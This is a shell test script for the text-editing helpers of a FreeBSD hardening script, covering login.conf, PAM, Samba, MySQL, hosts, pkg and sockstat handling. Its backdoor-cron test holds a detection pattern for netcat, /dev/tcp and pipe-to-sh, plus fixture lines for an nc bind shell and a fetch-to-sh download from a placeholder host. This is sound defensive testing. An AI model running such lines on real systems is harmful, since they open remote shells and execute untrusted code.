#!/bin/sh
# Unit tests for the FreeBSD script's text-editing helpers, run against FreeBSD-format sample files.
# Run in any POSIX environment; on Linux use BWK awk ("original-awk", the awk FreeBSD ships) to match FreeBSD.
#   usage: sh tests/test_helpers.sh cp19_freebsd_harden.sh
S="$1"; PASS=0; FAIL=0
W=$(mktemp -d); trap 'rm -rf "$W"' EXIT
t() { if eval "$2"; then PASS=$((PASS+1)); echo "PASS  $1"; else FAIL=$((FAIL+1)); echo "FAIL  $1"; fi; }

# load only the helper functions (everything between the helpers banner and the sections banner)
sed -n '/^# -* helpers$/,/^# =* sections$/p' "$S" > "$W/helpers.sh"
# shellcheck disable=SC2034  # used by the helpers loaded below
LOGFILE="$W/log"; BACKUP_DIR="$W/bk"; LOG_DIR="$W/logs"; QDIR="$W/q"; mkdir -p "$BACKUP_DIR" "$LOG_DIR" "$QDIR"
. "$W/helpers.sh"

# ---- login.conf (FreeBSD default class, abbreviated) ----
cat > "$W/login.conf" <<'EOF'
default:\
	:passwd_format=md5:\
	:copyright=/etc/COPYRIGHT:\
	:welcome=/var/run/motd:\
	:umask=022:\
	:ignoretime@:

standard:\
	:tc=default:
russian|Russian Users Accounts:\
	:umask=022:\
	:tc=default:
EOF
apply_login() {
    edit 's/:passwd_format=[a-z0-9]+:/:passwd_format=sha512:/' "$W/login.conf"
    _t=$(mktemp); awk '/^default:/{d=1} d && !u && /:umask=[0-9]+:/ {sub(/:umask=[0-9]+:/, ":umask=027:"); u=1} {print}' "$W/login.conf" > "$_t" && cat "$_t" > "$W/login.conf"; rm -f "$_t"
    edit '/:(passwordtime|warnpassword)=/d' "$W/login.conf"
    ins_after '^default:' '\t:passwordtime=90d:\\\n\t:warnpassword=14d:\\' "$W/login.conf"
}
apply_login; apply_login     # twice: must not duplicate
t "login.conf: sha512"                   "grep -q ':passwd_format=sha512:' '$W/login.conf'"
t "login.conf: passwordtime once"        "[ \$(grep -c 'passwordtime=90d' '$W/login.conf') -eq 1 ]"
t "login.conf: right after default:\\"   "sed -n 2p '$W/login.conf' | grep -q '^	:passwordtime=90d:\\\\\$'"
t "login.conf: warnpassword continues"   "sed -n 3p '$W/login.conf' | grep -q '^	:warnpassword=14d:\\\\\$'"
t "login.conf: default umask 027"        "awk '/^default:/,/^\$/' '$W/login.conf' | grep -q ':umask=027:'"
t "login.conf: russian class untouched"  "awk '/^russian/,0' '$W/login.conf' | grep -q ':umask=022:'"
t "login.conf: every default line continues" "awk '/^default:/{d=1} d && /:ignoretime@:/{exit} d && !/\\\\\$/ {bad=1} END{exit bad}' '$W/login.conf'"

# ---- /etc/pam.d/passwd ----
cat > "$W/passwd" <<'EOF'
# auth
auth		required	pam_unix.so		no_warn try_first_pass nullok
# password
#password	requisite	pam_passwdqc.so		enforce=requested
password	required	pam_unix.so		no_warn try_first_pass
EOF
apply_pam() {
    edit '/pam_passwdqc\.so/d' "$W/passwd"
    ins_before '^password[[:space:]]+required[[:space:]]+pam_unix\.so' 'password\trequisite\tpam_passwdqc.so\tmin=disabled,disabled,disabled,14,14 similar=deny retry=3 enforce=everyone' "$W/passwd"
}
apply_pam; apply_pam
t "pam: passwdqc once"                   "[ \$(grep -c pam_passwdqc '$W/passwd') -eq 1 ]"
t "pam: passwdqc before pam_unix"        "awk '/pam_passwdqc/{q=NR} /^password.*pam_unix/{u=NR} END{exit !(q && u && q<u)}' '$W/passwd'"
t "pam: tab separated, 14 chars"         "grep -q '^password	requisite	pam_passwdqc.so	min=disabled,disabled,disabled,14,14' '$W/passwd'"

# ---- smb4.conf [global] ----
printf '[global]\n   workgroup = WORKGROUP\n   guest ok = yes\n[share]\n   path = /srv\n   public = yes\n' > "$W/smb4.conf"
edit 's/^([[:space:]]*(guest ok|public)[[:space:]]*=[[:space:]]*)(yes|true)/\1no/' "$W/smb4.conf"
grep -qi 'server min protocol' "$W/smb4.conf" || ins_after '^\[global\]' '   server min protocol = SMB2_10\n   restrict anonymous = 2\n   map to guest = Never' "$W/smb4.conf"
t "smb4: guest/public off"               "! grep -qiE '(guest ok|public) *= *yes' '$W/smb4.conf'"
t "smb4: 3 lines inserted under [global]" "sed -n 2,4p '$W/smb4.conf' | grep -c '=' | grep -qx 3"

# ---- MySQL [mysqld] insert (pattern with escaped brackets) ----
printf '[client]
port = 3306
[mysqld]
datadir = /var/db/mysql
' > "$W/my.cnf"
ins_after '^\[mysqld\]' 'bind-address = 127.0.0.1
local-infile = 0' "$W/my.cnf"
t "my.cnf: bind-address right under [mysqld]" "[ \"\$(sed -n '/^.mysqld.\$/{n;p;}' '$W/my.cnf')\" = 'bind-address = 127.0.0.1' ]"
t "my.cnf: [client] section untouched"         "[ \"\$(sed -n '/^.client.\$/{n;p;}' '$W/my.cnf')\" = 'port = 3306' ]"

# ---- backdoor-cron line removal (must keep legitimate jobs such as backup.sh) ----
BADCRON='(^|[[:space:];|&(/])(nc|ncat|netcat|socat)([[:space:]]|$)|/dev/tcp|bash -i|sh -i|(curl|fetch|wget)[^|]*\|[[:space:]]*(ba)?sh|/tmp/|/var/tmp/'
printf '0 2 * * * /usr/home/alice/backup.sh
*/5 * * * * /usr/bin/nc -l 4444 -e /bin/sh
0 3 * * * fetch -o - http://x.example/p | sh
#*/1 * * * * nc commented
' > "$W/cron"
_t=$(mktemp); CRON_RE="$BADCRON" awk 'BEGIN{re=ENVIRON["CRON_RE"]} /^[[:space:]]*#/ || $0 !~ re' "$W/cron" > "$_t" && cat "$_t" > "$W/cron"; rm -f "$_t"
t "cron: backup.sh kept"                 "grep -q backup.sh '$W/cron'"
t "cron: nc listener removed"            "! grep -q 'nc -l 4444' '$W/cron'"
t "cron: fetch | sh removed"             "! grep -q 'fetch -o' '$W/cron'"
t "cron: comment left alone"             "grep -q '^#\*/1' '$W/cron'"

# ---- set_kv (periodic.conf) ----
printf 'daily_output="root"\n#daily_status_security_pkgaudit_enable="NO"\n' > "$W/periodic.conf"
set_kv "$W/periodic.conf" daily_status_security_pkgaudit_enable '"YES"' "="; set_kv "$W/periodic.conf" daily_status_security_pkgaudit_enable '"YES"' "="
t "set_kv: one active line, old one gone" "[ \$(grep -c pkgaudit '$W/periodic.conf') -eq 1 ] && grep -qx 'daily_status_security_pkgaudit_enable=\"YES\"' '$W/periodic.conf'"

# ---- /etc/hosts cleanup ----
printf '::1\t\tlocalhost localhost.my.domain\n127.0.0.1\tlocalhost localhost.my.domain\n10.6.6.6\twww.freebsd.org\n# comment\n' > "$W/hosts"
_t=$(mktemp); awk '/^[[:space:]]*(#|$)/ || /^(127\.0\.0\.1|::1|fe80::1%lo0)[[:space:]]/ {print; next} {print "# " $0}' "$W/hosts" > "$_t" && cat "$_t" > "$W/hosts"; rm -f "$_t"
t "hosts: redirect commented out"        "grep -q '^# 10.6.6.6' '$W/hosts' && grep -q '^127.0.0.1' '$W/hosts' && grep -q '^::1' '$W/hosts'"

# ---- pkg delete -n output parsing ----
cat > "$W/pkgdel.txt" <<'EOF'
Checking integrity... done (0 conflicting)
Deinstallation has been requested for the following 3 packages (of 0 packages in the universe):

Installed packages to be REMOVED:
	nmap-7.94_1
	py311-impacket-0.11.0
	john-1.9.0_8

Number of packages to be removed: 3
EOF
# shellcheck disable=SC2034  # read inside t()s eval
gone=$(awk '/to be REMOVED/{f=1;next} f&&NF{print $1} /^$/{if(f)exit}' "$W/pkgdel.txt" | sed 's/-[0-9][^-]*$//' | tr '\n' ' ')
t "pkg delete parse: names without versions" "[ \"\$gone\" = 'nmap py311-impacket john ' ]"

# ---- sockstat parsing ----
cat > "$W/sockstat.txt" <<'EOF'
USER     COMMAND    PID   FD  PROTO  LOCAL ADDRESS         FOREIGN ADDRESS
root     sshd       812   4   tcp4   *:22                  *:*
root     nc         1234  3   tcp4   *:1337                *:*
www      python3.11 4321  5   tcp4   127.0.0.1:8000        *:*
EOF
# shellcheck disable=SC2034
listen=$(awk 'NR>1 {print $2, $3, $6}' "$W/sockstat.txt" | tr '\n' ';')
t "sockstat parse: cmd pid addr"         "[ \"\$listen\" = 'sshd 812 *:22;nc 1234 *:1337;python3.11 4321 127.0.0.1:8000;' ]"

# ---- inlist / lower ----
t "inlist finds a word in a list"        "inlist nmap pkg nmap john"
t "inlist rejects a missing word"        "! inlist wireshark pkg nmap john"
t "lower"                                "[ \"\$(lower YeS)\" = yes ]"

echo; echo "helpers: $PASS passed, $FAIL failed"; [ "$FAIL" -eq 0 ]
